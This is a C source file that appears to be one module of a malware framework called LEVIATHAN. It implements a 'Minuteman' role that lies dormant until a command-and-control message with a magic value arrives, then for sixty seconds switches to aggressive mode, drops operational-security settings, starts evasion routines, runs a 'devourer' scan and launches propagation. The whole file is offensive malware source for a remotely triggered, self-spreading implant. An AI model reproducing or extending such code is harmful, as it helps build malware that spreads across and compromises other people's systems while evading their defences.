/*
 * LEVIATHAN — MINUTEMAN (Tier 3, Offense)
 * Triggered kinetic responder. Sits dormant until a C2 command with
 * magic 0x4D4D4D4D arrives, then for a 60 s window runs the strongest
 * package available (evasion stack, AGGRESSIVE mode, forced devourer
 * sweep, propagation run).
 *
 * Without an arming signal, the tick is essentially free.
 */

#include "../include/roles.h"
#include "../include/platform.h"

static u8  g_minuteman_armed;
static u64 g_minuteman_last_armed;

void lv_role_minuteman(void) {
    u8 *cmd = NULL;
    u32 cmd_len = 0;
    if (lv_c2_recv(&cmd, &cmd_len) && cmd && cmd_len >= 4) {
        if (*(u32 *)cmd == 0x4D4D4D4D) {
            g_minuteman_armed = 1;
            g_minuteman_last_armed = lv_plat_now_ms();
        }
        if (cmd) free(cmd);
    }

    u64 now = lv_plat_now_ms();
    if (!g_minuteman_armed) return;
    if (now - g_minuteman_last_armed > 60000) {
        g_minuteman_armed = 0;
        return;
    }

    g_state.mode = MODE_AGGRESSIVE;
    g_state.opsec_level = 0.0f;
    g_state.threat_level = 0.1f;       /* keep defenses loose */

    lv_evade_init();
    lv_devourer_scan();
    lv_propagation_run_all();

    if ((now - g_minuteman_last_armed) % 15000 < 30) {
        g_minuteman_armed = 0;
    }
}
